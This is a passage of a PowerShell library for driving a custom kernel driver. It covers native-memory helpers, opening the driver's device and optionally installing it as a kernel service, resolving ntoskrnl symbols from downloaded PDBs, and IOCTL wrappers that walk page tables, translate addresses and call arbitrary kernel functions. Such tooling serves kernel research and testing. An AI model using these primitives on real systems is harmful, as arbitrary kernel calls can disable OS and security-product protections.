                }
                if ($UsePointerSize) {
                    [Marshal]::WriteIntPtr($ptr, 0, [IntPtr]::new([long]$Size))
                } else {
                    [Marshal]::WriteInt32($ptr, 0, $Size)
                }
            }
            elseif ($InitialValue -ne 0) {
                if (-not $UsePointerSize) {
                    $outOfBounds = switch ($ValueType) {
                        'byte'  { $InitialValue -lt [byte]::MinValue -or $InitialValue -gt [byte]::MaxValue }
                        'short' { $InitialValue -lt [int16]::MinValue -or $InitialValue -gt [int16]::MaxValue }
                        'int'   { $InitialValue -lt [int32]::MinValue -or $InitialValue -gt [int32]::MaxValue }
                        'long'  { $false }
                    }
                    if ($outOfBounds) {
                        [Marshal]::FreeHGlobal($ptr)
                        throw [System.ArgumentOutOfRangeException]::new("InitialValue ($InitialValue) outside valid range for '$ValueType'.")
                    }
                }

                $requiredSize = switch ($ValueType) {
                    'byte'  { 1 }
                    'short' { 2 }
                    'int'   { 4 }
                    'long'  { 8 }
                }
                if ($UsePointerSize) { $requiredSize = [IntPtr]::Size }

                if ($Size -lt $requiredSize) {
                    [Marshal]::FreeHGlobal($ptr)
                    throw [System.ArgumentException]::new("Buffer overflow: allocated $Size byte(s), '$ValueType' requires $requiredSize.")
                }

                if ($UsePointerSize) {
                    [Marshal]::WriteIntPtr($ptr, 0, [IntPtr]::new($InitialValue))
                } else {
                    switch ($ValueType) {
                        'byte'  { [Marshal]::WriteByte($ptr, 0, [byte]$InitialValue) }
                        'short' { [Marshal]::WriteInt16($ptr, 0, [int16]$InitialValue) }
                        'int'   { [Marshal]::WriteInt32($ptr, 0, [int32]$InitialValue) }
                        'long'  { [Marshal]::WriteInt64($ptr, 0, [int64]$InitialValue) }
                    }
                }
            }
            return $ptr
        }
    }
}
function Release-IntPtr {
    param (
        [Parameter(Mandatory=$false)]
        [Object]$handle,

        [ValidateSet("HGlobal", "NtHandle", "Auto")]
        [string]$Method = "HGlobal"
    )

    # Inline IsValid-IntPtr
    if ($null -eq $handle) { return }
    if ($handle -is [IntPtr]) {
        if ($handle -eq [IntPtr]::Zero) { return }
    }
    elseif ($handle -is [UIntPtr]) {
        if ($handle -eq [UIntPtr]::Zero) { return }
    }
    elseif ($handle -is [ValueType]) {
        $val = if ([IntPtr]::Size -eq 4) { [int32]$handle } else { [int64]$handle }
        if ([IntPtr]$val -eq [IntPtr]::Zero) { return }
    }
    else { return }

    [IntPtr]$ptrToFree = $handle

    switch ($Method) {
        "HGlobal"  { [Marshal]::FreeHGlobal($ptrToFree) }
        "NtHandle" { $null = $KHNtApi::NtClose($ptrToFree) }
        "Auto"     {
            try   { [Marshal]::FreeHGlobal($ptrToFree) }
            catch { $null = $KHNtApi::CloseHandle($ptrToFree) }
        }
    }

    if ($handle.Value) { $handle.Value = 0 }
    $handle    = $null
    $ptrToFree = 0
}
function Init-NativeString {
    param (
        [string]$Value = "",

        [Parameter(Mandatory = $true)]
        [ValidateSet('Ansi', 'Unicode')]
        [string]$Encoding,

        [Int32]$Length = 0,
        [Int32]$MaxLength = 0,
        [Int32]$BufferSize = 0
    )

    if ([string]::IsNullOrEmpty($Value)) {
        $blockSize = if ([IntPtr]::Size -gt 4) { 0x10 } else { 0x08 }
        $stringPtr = Set-IntPtr -Size $blockSize
        $stringVal = Set-IntPtr -Size 0x02
        [Marshal]::WriteInt16($stringPtr,  0x02, 0x02)
        [Marshal]::WriteIntPtr($stringPtr, [IntPtr]::Size, $stringVal)
        return $stringPtr
    }

    if ($Encoding -eq 'Ansi') {
        $requiredSize = [System.Text.Encoding]::ASCII.GetByteCount($Value)
    } else {
        $requiredSize = [System.Text.Encoding]::Unicode.GetByteCount($Value)
    }

    if ($BufferSize -gt 0 -and $BufferSize -lt $requiredSize) {
        throw "BufferSize ($BufferSize) is smaller than the encoded string size ($requiredSize)."
    }

    $blockSize = if ([IntPtr]::Size -gt 4) { 0x10 } else { 0x08 }
    $stringPtr = Set-IntPtr -Size $blockSize

    if ($Encoding -eq 'Ansi') {
        if ($Length -le 0) {
            $Length = [System.Text.Encoding]::ASCII.GetByteCount($Value)
            if ($Length -ge 0xFFFE) { $Length = 0xFFFC }
        }
        if ($BufferSize -gt 0) {
            $bufferPtr = Set-IntPtr -Size $BufferSize
            $bytes = [System.Text.Encoding]::ASCII.GetBytes($Value)
            [Marshal]::Copy($bytes, 0, $bufferPtr, $bytes.Length)
        } else {
            $bufferPtr = [Marshal]::StringToHGlobalAnsi($Value)
        }
        if ($MaxLength -le 0) { $maxLength = $Length + 1 }
    }
    else {
        if ($Length -le 0) {
            $Length = $Value.Length * 2
            if ($Length -ge 0xFFFE) { $Length = 0xFFFC }
        }
        if ($BufferSize -gt 0) {
            $bufferPtr = Set-IntPtr -Size $BufferSize
            $bytes = [System.Text.Encoding]::Unicode.GetBytes($Value)
            [Marshal]::Copy($bytes, 0, $bufferPtr, $bytes.Length)
        } else {
            $bufferPtr = [Marshal]::StringToHGlobalUni($Value)
        }
        if ($MaxLength -le 0) { $maxLength = $Length + 2 }
    }

    [Marshal]::WriteInt16($stringPtr, 0, $Length)
    [Marshal]::WriteInt16($stringPtr, 2, $maxLength)
    [Marshal]::WriteIntPtr($stringPtr, [IntPtr]::Size, $bufferPtr)
    return $stringPtr
}
function Release-NativeString {
    param (
        [Parameter(Mandatory = $true)]
        [IntPtr]$StringPtr
    )

    if ($StringPtr -eq [IntPtr]::Zero) {
        Write-Warning 'Failed to free pointer: The pointer is null'
        return
    }

    try {
        $bufferPtr = [Marshal]::ReadIntPtr($StringPtr, [IntPtr]::Size)
        if ($bufferPtr -ne [IntPtr]::Zero) {
            [Marshal]::FreeHGlobal($bufferPtr)
        }
        [Marshal]::FreeHGlobal($StringPtr)
    }
    catch {
        Write-Warning 'An error occurred while attempting to free memory'
    }
}
Function Invoke-DriveCall {
    param(
        [Int32]$Mode = 0,       # 0 = DeviceIoControl, 1 = NtDeviceIoControlFile
        [IntPtr]$FileHandle,
        [Int32]$IoCtrlCode,
        [IntPtr]$InOutPtr,
        [Int32]$InputSize = 0,
        [Int32]$OutputSize = 0
    )

    if ($Mode -eq 0) {
        #  Mode 0: kernel32!DeviceIoControl 
        [UInt32]$bytesReturned = 0
        $hr = $KHNtApi::DeviceIoControl(
            $FileHandle,
            [UInt32]$IoCtrlCode,
            $InOutPtr,
            [UInt32]$InputSize,
            $InOutPtr,
            [UInt32]$OutputSize,
            [ref]$bytesReturned,
            [IntPtr]::Zero
        )
        return [PSCustomObject][Ordered]@{
            Success  = [bool]$hr
            NTSTATUS = "0x$(([Int32](![bool]$hr)).ToString('X8'))"
            BytesRet = $bytesReturned
        }
    }
    else {
        #  Mode 1: ntdll!NtDeviceIoControlFile 
        $IoStatus = Set-IntPtr -Size 16
        try {
            $NTSTATUS = $KHNtApi::NtDeviceIoControlFile(
                $FileHandle,
                [IntPtr]::Zero,   # Event
                [IntPtr]::Zero,   # ApcRoutine
                [IntPtr]::Zero,   # ApcContext
                $IoStatus,
                [UInt32]$IoCtrlCode,
                $InOutPtr,
                [UInt32]$InputSize,
                $InOutPtr,
                [UInt32]$OutputSize
            )

            # STATUS_PENDING (259) wait for completion
            if ($NTSTATUS -eq 259) {
                $null = $KHNtApi::NtWaitForSingleObject($FileHandle, $false, [IntPtr]::Zero)
                $NTSTATUS = [Marshal]::ReadInt64($IoStatus, 0)
            }

            $bytesReturned = [Marshal]::ReadInt64($IoStatus, 8)
            return [PSCustomObject][Ordered]@{
                Success  = ($NTSTATUS -ge 0)
                NTSTATUS = "0x$($NTSTATUS.ToString('X8'))"
                BytesRet = $bytesReturned
            }
        }
        finally {
            Release-IntPtr $IoStatus -Method Auto
        }
    }
}
function Get-DriverHandle {
<#
.SYNOPSIS
    Opens an NtCreateFile handle to a driver device object.

.DESCRIPTION
    Two modes of operation:
    - With -LoadService: creates/starts a kernel service (like the original
      PPLcontrol version), then opens the device handle.
    - Without -LoadService (default): just opens the device handle.
      Use this when the driver was loaded via Map-Driver or Invoke-Driver.

.PARAMETER FileName
    The driver/service name, e.g. 'KernelHelper'.
    Used as the service name AND as the device object name.

.PARAMETER AlternativeName
    Optional alternate device name. If omitted, defaults to FileName.
    Example: driver service = 'MyDriver' but device = 'MyDev'.

.PARAMETER Symbolic
    The NT path prefix: '??' (default) for \\??\DevName, or 'Device' for
    \\Device\DevName.

.PARAMETER LoadService
    When specified, creates and starts a kernel service before opening
    the handle. The .sys file must exist at C:\Windows\System32\<FileName>.sys.

.EXAMPLE
    # Open handle to already-loaded driver (Map-Driver / Invoke-Driver)
    $hFile = Get-DriverHandle -FileName KernelHelper

    # Open with alternate device name
    $hFile = Get-DriverHandle -FileName MyDriver -AlternativeName MyDev

    # Load as service first, then open handle (like original PPLcontrol)
    $hFile = Get-DriverHandle -FileName KernelHelper -LoadService

    # Using \\Device\ path prefix
    $hFile = Get-DriverHandle -FileName KernelHelper -Symbolic Device
#>
    param(
        [string]$FileName        = '',
        [string]$AlternativeName = '',
        [string]$Symbolic        = '??',
        [switch]$LoadService
    )

    if ([String]::IsNullOrEmpty($AlternativeName)) {
        $AlternativeName = $FileName
    }

    # --- Optional: Service load (matches original PPLcontrol behavior) ---
    if ($LoadService) {
        $Service = Get-Service -Name $FileName -ErrorAction SilentlyContinue
        if (!$Service) {
            sc.exe create $FileName type= kernel start= auto binPath= "C:\windows\system32\$FileName.sys" DisplayName= "KH Service" | Out-Null
            Start-Service -Name $FileName | Out-Null
            Start-Sleep -Seconds 1 | Out-Null
        } elseif ($Service.Status -ne 'Running') {
            Restart-Service -Name $FileName -Force | Out-Null
            Start-Sleep -Seconds 1 | Out-Null
        }
        $Service = Get-Service -Name $FileName
        if (!$Service -or $Service.Status -ne 'Running') {
            Write-Host
            Write-Warning "Service failed to load ... Safe Exit"
            Write-Host
            throw "Failed to load service '$FileName'"
        }
    }

    # --- NtCreateFile to open device handle ---
    $FileHandle       = [IntPtr]::Zero
    $IoStatusBlock    = Set-IntPtr -Size 16
    $ObjectAttributes = Set-IntPtr -Size 48 -WriteSizeAtZero
    $filePath         = "\$Symbolic\$AlternativeName"
    $ObjectName       = Init-NativeString -Encoding Unicode -Value $filePath

    [Marshal]::WriteIntPtr($ObjectAttributes, 0x10, $ObjectName)
    [Marshal]::WriteInt32($ObjectAttributes,  0x18, 0x40)  # OBJ_CASE_INSENSITIVE

    $hr = $KHNtApi::NtCreateFile(
        ([ref]$FileHandle),   # OUT PHANDLE
        0xC0000000,           # GENERIC_READ | GENERIC_WRITE
        $ObjectAttributes,    # POBJECT_ATTRIBUTES
        $IoStatusBlock,       # PIO_STATUS_BLOCK
        [IntPtr]::Zero,       # AllocationSize
        0x00,                 # FileAttributes
        0x03,                 # FILE_SHARE_READ | FILE_SHARE_WRITE
        0x01,                 # FILE_OPEN (OPEN_EXISTING)
        0x00,                 # CreateOptions
        [IntPtr]::Zero,       # EaBuffer
        0x00                  # EaLength
    )

    # --- Cleanup temp allocations ---
    Release-IntPtr -handle $IoStatusBlock
    Release-IntPtr -handle $ObjectAttributes
    Release-NativeString -StringPtr $ObjectName

    if ($hr -ne 0) {
        Write-Warning ("Get-DriverHandle: NtCreateFile failed with NTSTATUS 0x{0:X8} for path '{1}'" -f $hr, $filePath)
        return [IntPtr]::Zero
    }

    return $FileHandle
}
function Resolve-ExportAddress {
    [CmdletBinding()]
    param (
        [Parameter(Mandatory = $true)]
        [string]$DllName,

        [Parameter(Mandatory = $true)]
        [string]$FunctionName,

        [Parameter(Mandatory = $false)]
        [int]$BytesToRead = 25
    )

    function Convert-RVAToFileOffset([int]$Rva, [PSObject[]]$SectionHeaders) {
        foreach ($Section in $SectionHeaders) {
            if ($Rva -ge $Section.VirtualAddress -and $Rva -lt ($Section.VirtualAddress + $Section.VirtualSize)) {
                return $Rva - $Section.VirtualAddress + $Section.PointerToRawData
            }
        }
        return $Rva
    }

    $DllPath = Join-Path -Path $env:windir -ChildPath "System32\$DllName"
    if (-not (Test-Path $DllPath)) {
        Write-Error "DLL file not found at: $DllPath"
        return $null
    }

    $FileByteArray = [System.IO.File]::ReadAllBytes($DllPath)
    $Handle = [GCHandle]::Alloc($FileByteArray, 'Pinned')
    $PEBaseAddr = $Handle.AddrOfPinnedObject()

    try {
        $DosHeader = [Marshal]::PtrToStructure($PEBaseAddr, [Type] [PE+_IMAGE_DOS_HEADER])
        $PointerNtHeader = [IntPtr]($PEBaseAddr.ToInt64() + $DosHeader.e_lfanew)

        $NtHeader32 = [Marshal]::PtrToStructure($PointerNtHeader, [Type] [PE+_IMAGE_NT_HEADERS32])
        $Architecture = $NtHeader32.FileHeader.Machine.ToString()
        $PEStruct = @{}

        if ($Architecture -eq 'AMD64') {
            $PEStruct['NT_HEADER'] = [PE+_IMAGE_NT_HEADERS64]
        } elseif ($Architecture -eq 'I386') {
            $PEStruct['NT_HEADER'] = [PE+_IMAGE_NT_HEADERS32]
        } else {
            Write-Error "Unsupported architecture: $Architecture"
            return $null
        }

        $NtHeader = [Marshal]::PtrToStructure($PointerNtHeader, [Type] $PEStruct['NT_HEADER'])
        $NumSections = $NtHeader.FileHeader.NumberOfSections

        $PointerSectionHeader = [IntPtr] ($PointerNtHeader.ToInt64() + [Marshal]::SizeOf([Type] $PEStruct['NT_HEADER']))
        $SectionHeaders = New-Object PSObject[]($NumSections)
        for ($i = 0; $i -lt $NumSections; $i++) {
            $SectionHeaders[$i] = [Marshal]::PtrToStructure(
                [IntPtr]($PointerSectionHeader.ToInt64() + ($i * [Marshal]::SizeOf([Type] [PE+_IMAGE_SECTION_HEADER]))),
                [Type] [PE+_IMAGE_SECTION_HEADER]
            )
        }

        if ($NtHeader.OptionalHeader.DataDirectory[0].VirtualAddress -eq 0) {
            Write-Error "Module does not contain any exports."
            return $null
        }

        $ExportDirRVA    = $NtHeader.OptionalHeader.DataDirectory[0].VirtualAddress
        $ExportDirOffset = Convert-RVAToFileOffset -Rva $ExportDirRVA -SectionHeaders $SectionHeaders
        $ExportDirectory = [Marshal]::PtrToStructure(
            [IntPtr]($PEBaseAddr.ToInt64() + $ExportDirOffset),
            [Type] [PE+_IMAGE_EXPORT_DIRECTORY]
        )

        $AddressOfNamesOffset        = Convert-RVAToFileOffset -Rva $ExportDirectory.AddressOfNames        -SectionHeaders $SectionHeaders
        $AddressOfNameOrdinalsOffset = Convert-RVAToFileOffset -Rva $ExportDirectory.AddressOfNameOrdinals -SectionHeaders $SectionHeaders
        $AddressOfFunctionsOffset    = Convert-RVAToFileOffset -Rva $ExportDirectory.AddressOfFunctions    -SectionHeaders $SectionHeaders

        for ($i = 0; $i -lt $ExportDirectory.NumberOfNames; $i++) {
            $nameRVA = [Marshal]::ReadInt32([IntPtr]($PEBaseAddr.ToInt64() + $AddressOfNamesOffset + ($i * 4)))
            $funcNameOffset = Convert-RVAToFileOffset -Rva $nameRVA -SectionHeaders $SectionHeaders
            $funcName = [Marshal]::PtrToStringAnsi([IntPtr]($PEBaseAddr.ToInt64() + $funcNameOffset))

            if ($funcName -eq $FunctionName) {
                $ordinal = [Marshal]::ReadInt16([IntPtr]($PEBaseAddr.ToInt64() + $AddressOfNameOrdinalsOffset + ($i * 2)))
                $funcRVA = [Marshal]::ReadInt32([IntPtr]($PEBaseAddr.ToInt64() + $AddressOfFunctionsOffset + ($ordinal * 4)))

                if ($funcRVA -ge $ExportDirRVA -and $funcRVA -lt ($ExportDirRVA + $NtHeader.OptionalHeader.DataDirectory[0].Size)) {
                    Write-Error "Function '$FunctionName' is a forwarded export and cannot be read."
                    return $null
                }

                $funcFileOffset = Convert-RVAToFileOffset -Rva $funcRVA -SectionHeaders $SectionHeaders
                if ($funcFileOffset -ge $FileByteArray.Length) {
                    Write-Error "Function RVA points outside the file."
                    return $null
                }

                $bytesAvailable = $FileByteArray.Length - $funcFileOffset
                if ($BytesToRead -gt $bytesAvailable) {
                    $BytesToRead = $bytesAvailable
                    Write-Warning "Reading to end of file ($BytesToRead bytes)."
                }

                $funcBytes = $FileByteArray[$funcFileOffset..($funcFileOffset + $BytesToRead - 1)]
                return [PSCustomObject]@{
                    Name       = $FunctionName
                    RVA        = $funcRVA
                    FileOffset = $funcFileOffset
                    Bytes      = $funcBytes
                    StaticBase = "0x{0:X}" -f $NtHeader.OptionalHeader.ImageBase
                }
            }
        }

        Write-Error "Function '$FunctionName' not found in DLL."
        return $null
    } finally {
        $Handle.Free()
    }
}
function Resolve-SymbolRva {
    param (
        [string]  $BinaryPath     = "C:\Windows\System32\ntoskrnl.exe",
        [string[]]$FunctionName   = @("MiAllocateVirtualMemory"),
        [string]  $DownloadFolder = "C:\Symbols"
    )

    # Phase 1: Parse PE headers using [PE] structs
    $bytes  = [System.IO.File]::ReadAllBytes($BinaryPath)
    $pinned = [GCHandle]::Alloc($bytes, [GCHandleType]::Pinned)

    try {
        $pBase = $pinned.AddrOfPinnedObject()

        $DOS = [Marshal]::PtrToStructure($pBase, [Type][PE+_IMAGE_DOS_HEADER])
        $NT  = [Marshal]::PtrToStructure(
            [IntPtr]($pBase.ToInt64() + $DOS.e_lfanew),
            [Type][PE+_IMAGE_NT_HEADERS64]
        )

        $ImageBase    = $NT.OptionalHeader.ImageBase
        $debugDirRVA  = $NT.OptionalHeader.DataDirectory[6].VirtualAddress
        $debugDirSize = $NT.OptionalHeader.DataDirectory[6].Size

        if ($debugDirRVA -eq 0) { throw "No debug directory in PE." }

        # Build sections array + RVA-to-offset converter
        $secBase  = $pBase.ToInt64() + $DOS.e_lfanew + [Marshal]::SizeOf([Type][PE+_IMAGE_NT_HEADERS64])
        $secSize  = [Marshal]::SizeOf([Type][PE+_IMAGE_SECTION_HEADER])
        $Sections = @(0..($NT.FileHeader.NumberOfSections - 1) | % {
            [Marshal]::PtrToStructure([IntPtr]($secBase + ($_ * $secSize)), [Type][PE+_IMAGE_SECTION_HEADER])
        })

        $RvaToOffset = {
            param([uint32]$Rva)
            foreach ($s in $Sections) {
                if ($Rva -ge $s.VirtualAddress -and $Rva -lt ($s.VirtualAddress + $s.SizeOfRawData)) {
                    return $Rva - $s.VirtualAddress + $s.PointerToRawData
                }
            }
            throw "RVA 0x$($Rva.ToString('X')) not found in any section."
        }

        # Walk debug directory entries looking for IMAGE_DEBUG_TYPE_CODEVIEW (2)
        $debugDirFileOffset = & $RvaToOffset $debugDirRVA

        $pdbName = $null
        $pdbGuid = $null
        $pdbAge  = 0
        $dbgEntrySize = [Marshal]::SizeOf([Type][PE+_IMAGE_DEBUG_DIRECTORY])
        $numEntries   = [int]($debugDirSize / $dbgEntrySize)

        for ($i = 0; $i -lt $numEntries; $i++) {
            $dbg = [Marshal]::PtrToStructure(
                [IntPtr]($pBase.ToInt64() + $debugDirFileOffset + ($i * $dbgEntrySize)),
                [Type][PE+_IMAGE_DEBUG_DIRECTORY]
            )

            if ($dbg.Type -ne 2) { continue }  # Not CodeView

            # Read RSDS signature at PointerToRawData
            $pRsds = [IntPtr]($pBase.ToInt64() + $dbg.PointerToRawData)
            $sig = [Marshal]::PtrToStringAnsi($pRsds, 4)

            if ($sig -ne 'RSDS') { continue }

            # RSDS layout: 4-byte sig | 16-byte GUID | 4-byte Age | null-terminated PDB name
            $guidBytes = [byte[]]::new(16)
            [Marshal]::Copy([IntPtr]($pRsds.ToInt64() + 4), $guidBytes, 0, 16)
            $pdbGuid = (New-Object Guid (, $guidBytes)).ToString("N").ToUpper()
            $pdbAge  = [uint32][Marshal]::ReadInt32($pRsds, 20)

            $pdbName = Split-Path ([Marshal]::PtrToStringAnsi([IntPtr]($pRsds.ToInt64() + 24))) -Leaf
            break
        }

        if (-not $pdbName) { throw "RSDS CodeView record not found in debug directory." }

    } finally {
        $pinned.Free()
    }

    # Phase 2: Download PDB if missing
    $destination = Join-Path $DownloadFolder "$pdbName\$pdbGuid$pdbAge\$pdbName"
    if (-not (Test-Path $destination)) {
        Write-Warning "PDB missing locally. Downloading..."
        New-Item -ItemType Directory -Path (Split-Path $destination) -Force | Out-Null
        $url = "https://msdl.microsoft.com/download/symbols/$pdbName/$pdbGuid$pdbAge/$pdbName"
        Invoke-WebRequest -Uri $url -OutFile $destination -UserAgent "Microsoft-Symbol-Server/10.0.0.0"
    }

    # Phase 3: Resolve symbols via dbghelp
    $hPseudo = [IntPtr]::new(0xDEAD0000 + (Get-Random -Max 0xFFFF))

    $SIZEOF_SYMBOL_INFO = 88    # sizeof(SYMBOL_INFO) without Name buffer
    $MAX_SYM_NAME       = 2000  # max symbol name length
    $BufferSize          = $SIZEOF_SYMBOL_INFO + $MAX_SYM_NAME

    $PdbDir = Split-Path $destination
    [void]$KHNtApi::SymInitialize($hPseudo, $PdbDir, $false)

    try {
        $modBase = $KHNtApi::SymLoadModuleEx(
            $hPseudo, [IntPtr]::Zero, $destination, $null,
            $ImageBase, [uint32]0, [IntPtr]::Zero, [uint32]0
        )
        if ($modBase -eq 0) { throw "Failed to load module in dbghelp." }

        $pSymbolInfo = Set-IntPtr -Size $BufferSize -InitialValue $SIZEOF_SYMBOL_INFO
        [Marshal]::WriteInt32($pSymbolInfo, 76, $MAX_SYM_NAME)  # MaxNameLen offset

        $results = @{}

        foreach ($name in $FunctionName) {
            $matched = $KHNtApi::SymFromName($hPseudo, $name, $pSymbolInfo)
            if ($matched) {
                $addr = [Marshal]::ReadInt64($pSymbolInfo, 56)   # Address offset
                $results[$name] = [int64]($addr - $ImageBase)
            } else {
                Write-Warning "Symbol not found: $name"
                $results[$name] = $null
            }
        }

        Release-IntPtr -handle $pSymbolInfo -Method HGlobal

    } finally {
        [void]$KHNtApi::SymCleanup($hPseudo)
    }

    # Return
    if ($FunctionName.Count -eq 1) {
        $val = $results[$FunctionName[0]]
        if ($null -eq $val) { throw "Function '$($FunctionName[0])' not found." }
        return $val
    }

    return $results
}
function Format-HexView {
    [CmdletBinding(DefaultParameterSetName = "ByteArray")]
    param (
        # Parameter Set 1: Standard Byte Array Input
        [Parameter(Mandatory = $true, ValueFromPipeline = $true, ParameterSetName = "ByteArray")]
        [byte[]]$Data,

        # Parameter Set 2: Direct Unmanaged Pointer Input
        [Parameter(Mandatory = $true, Position = 0, ParameterSetName = "Pointer")]
        [IntPtr]$Address,

        [Parameter(Mandatory = $true, Position = 1, ParameterSetName = "Pointer")]
        [int]$Size,

        [ValidateSet("4x", "8x", "16x")]
        [string]$Mode = "8x"
    )

    begin {
        $fullBuffer = [System.Collections.Generic.List[byte]]::new()
        $Count = [int]($Mode.Replace("x", ""))
        
        if ($PsCmdlet.ParameterSetName -eq "Pointer") {
            if ($Address -eq [IntPtr]::Zero -or $Size -le 0) {
                Write-Error "Invalid memory pointer address or size requested."
                return
            }
            $tempArray = [byte[]]::new($Size)
            [Marshal]::Copy($Address, $tempArray, 0, $Size)
            $fullBuffer.AddRange($tempArray)
        }
    }
    process {
        # Validated: Null check keeps 0x00 bytes intact through pipeline unrolling
        if ($PsCmdlet.ParameterSetName -eq "ByteArray" -and $null -ne $Data) {
            $fullBuffer.AddRange($Data)
        }
    }
    end {
        if ($fullBuffer.Count -eq 0) {
            Write-Warning "Hex view buffer is empty."
            return
        }

        Write-Host "--- Total: $($fullBuffer.Count) bytes | Alignment: $Mode ---" -ForegroundColor Cyan
        
        for ($i = 0; $i -lt $fullBuffer.Count; $i += $Count) {
            $remaining = [Math]::Min($Count, $fullBuffer.Count - $i)
            
            $hexElements = [string[]]::new($remaining)
            for ($j = 0; $j -lt $remaining; $j++) {
                $hexElements[$j] = "{0:X2}" -f $fullBuffer[$i + $j]
            }
            
            $hexPart = $hexElements -join " "
            "{0:X4} : {1}" -f $i, $hexPart
        }
    }
}
function Assert-KernelHandle {
    param([Parameter(Mandatory)][IntPtr]$Handle)
    if ($Handle -eq [IntPtr]::Zero) {
        throw "Invalid KernelHelper handle (IntPtr.Zero)."
    }
}
#endregion
#region Helpers
# IOCTL_GET_KERNEL_MODULE (0x80C -> 0x222030) | Size: 272 bytes
function Get-KernelModuleInfo {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [string]$ModuleName = "ntoskrnl.exe"
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 272
    try {
        if (-not [string]::IsNullOrEmpty($ModuleName)) {
            $nameBytes = [System.Text.Encoding]::ASCII.GetBytes($ModuleName)
            $copyLen   = [Math]::Min($nameBytes.Length, 255)
            [Marshal]::Copy($nameBytes, 0, $inOutPtr, $copyLen)
        }

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222030 -InOutPtr $inOutPtr -InputSize 272 -OutputSize 272
        [PSCustomObject]@{
            ModuleName = $ModuleName
            ImageBase  = [Int64][Marshal]::ReadInt64($inOutPtr, 256)
            ImageSize  = [Int32][Marshal]::ReadInt32($inOutPtr, 264)
            Status     = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_VA_TO_PA (0x809 -> 0x222024) | Size: 24 bytes
function Convert-VirtualToPhysicalAddress {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$VirtualAddress,
        [Int32]$ProcessId = 0,
        [Int32]$LockPage = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 24 -TypeSize ([Int32], [Int32], [Int64], [Int64]) -Values ($ProcessId, $LockPage, $VirtualAddress, 0)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222024 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24
        $pa     = [Int64][Marshal]::ReadInt64($inOutPtr, 16)

        [PSCustomObject]@{
            ProcessId       = $ProcessId
            LockPage        = $LockPage
            VirtualAddress  = $VirtualAddress
            PhysicalAddress = $pa
            Status          = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_CALL_KERNEL_VA (0x80D -> 0x222034) | Size: 120 bytes
function Invoke-KernelFunctionAtVa {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$FunctionVA,
        [Int64[]]$Args = @()
    )
    Assert-KernelHandle $Handle
    if ($FunctionVA -eq 0) { throw "FunctionVA cannot be 0." }
    if ($Args.Count -gt 12) { throw "IOCTL_CALL_KERNEL_VA supports at most 12 arguments (received $($Args.Count))." }

    $argCount = if ($Args) { [Int32]$Args.Count } else { 0 }
    $inOutPtr = Set-IntPtr -Size 120

    try {
        [Marshal]::WriteInt64($inOutPtr, 0,  $FunctionVA)
        [Marshal]::WriteInt32($inOutPtr, 8,  $argCount)
        [Marshal]::WriteInt32($inOutPtr, 12, 0)

        for ($i = 0; $i -lt 12; $i++) {
            $val = if ($i -lt $argCount) { [Int64]$Args[$i] } else { [Int64]0 }
            [Marshal]::WriteInt64($inOutPtr, 16 + ($i * 8), $val)
        }

        $status  = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222034 -InOutPtr $inOutPtr -InputSize 120 -OutputSize 120
        $callRet = [Int64][Marshal]::ReadInt64($inOutPtr, 112)

        [PSCustomObject]@{
            FunctionVA  = $FunctionVA
            ArgCount    = $argCount
            Args        = $Args
            ReturnValue = $callRet
            Status      = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_WALK_PAGE_TABLES (0x80F -> 0x22203C) | Size: 80 bytes
function Resolve-PageTableWalk {
    [CmdletBinding(DefaultParameterSetName = 'Int64')]
    param(
        [Parameter(Mandatory = $true)]
        [IntPtr]$Handle,

        [Parameter(Mandatory = $true, ParameterSetName = 'Default', Position = 0)]
        [Int64]$VA = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'Int32', Position = 0)]
        [Int32]$VA32 = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'Int64', Position = 0)]
        [Int64]$VA64 = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'IntPtr', Position = 0)]
        [IntPtr]$VAPtr = 0,

        [Parameter(Mandatory = $false, Position = 1)]
        [ValidateRange(0, [Int32]::MaxValue)]
        [Int32]$ProcessID = 4
    )

    Assert-KernelHandle $Handle

    switch ($PSCmdlet.ParameterSetName) {
        'Int32'  { $VA = [Int64]([Int32]$VA32) }
        'Int64'  { $VA = [BitConverter]::ToInt64([BitConverter]::GetBytes([Int64]$VA64), 0) }
        'IntPtr' { $VA = [BitConverter]::ToInt64([BitConverter]::GetBytes([Int64]$VAPtr), 0) }
    }

    $vaInt64  = [BitConverter]::ToInt64([BitConverter]::GetBytes($VA), 0)
    $inOutPtr = Set-IntPtr -Size 80
    try {
        [Marshal]::WriteInt32($inOutPtr, 0, $ProcessID)
        [Marshal]::WriteInt64($inOutPtr, 8, $vaInt64)

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22203C -InOutPtr $inOutPtr -InputSize 80 -OutputSize 80

        $pageSizeBytes = [Marshal]::ReadInt32($inOutPtr, 4)
        $failedCode    = [Marshal]::ReadInt32($inOutPtr, 72)

        $pageLabel = switch ($pageSizeBytes) {
            0x1000     { "4KB" }
            0x200000   { "2MB" }
            0x40000000 { "1GB" }
            default    { "Unmapped" }
        }

        $failedLabel = switch ($failedCode) {
            1 { "PML4 (Present=0)" }
            2 { "PDPT (Present=0)" }
            3 { "PD (Present=0)" }
            4 { "PT (Present=0)" }
            default { $null }
        }

        [PSCustomObject]@{
            ProcessId       = $ProcessID
            Eprocess        = [Marshal]::ReadInt64($inOutPtr, 16)
            CR3             = [Marshal]::ReadInt64($inOutPtr, 24)
            VirtualAddress  = $VA
            PML4E           = [Marshal]::ReadInt64($inOutPtr, 32)
            PDPTE           = [Marshal]::ReadInt64($inOutPtr, 40)
            PDE             = [Marshal]::ReadInt64($inOutPtr, 48)
